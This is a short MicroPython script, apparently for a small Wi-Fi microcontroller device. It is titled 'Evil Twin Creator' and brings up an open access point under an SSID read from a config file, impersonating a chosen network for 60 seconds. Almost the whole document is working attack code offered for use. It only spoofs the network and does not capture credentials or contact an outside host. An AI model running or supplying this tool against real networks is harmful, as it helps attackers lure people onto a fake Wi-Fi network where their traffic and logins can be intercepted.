# Evil Twin Creator
# Author: DeZer0 Tech Team
# Version: v1.0

import network
import ujson
import time

print("--- Evil Twin Creator ---")

def create_evil_twin(ssid):
    """
    Creates a fake access point with a spoofed SSID.
    """
    ap_if = network.WLAN(network.AP_IF)
    ap_if.active(True)
    ap_if.config(essid=ssid, authmode=network.AUTH_OPEN)

    print(f"Created Evil Twin access point with SSID: {ssid}")

    # Keep the network up for 60 seconds
    time.sleep(60)

    ap_if.active(False)

    print("--- Evil Twin Deactivated ---")

    results_payload = {
        "type": "evil_twin_creator_results",
        "ssid": ssid,
        "status": "complete"
    }

    print("RESULT:" + ujson.dumps(results_payload))

# --- Main execution of this script ---
try:
    with open('config.json', 'r') as f:
        config = ujson.load(f)

    ssid = config.get("ssid")

    if ssid:
        create_evil_twin(ssid)
    else:
        print("Error: SSID not provided in config.json")

except OSError:
    print("No config.json file found.")

except Exception as e:
    print(f"Script Error: {e}")
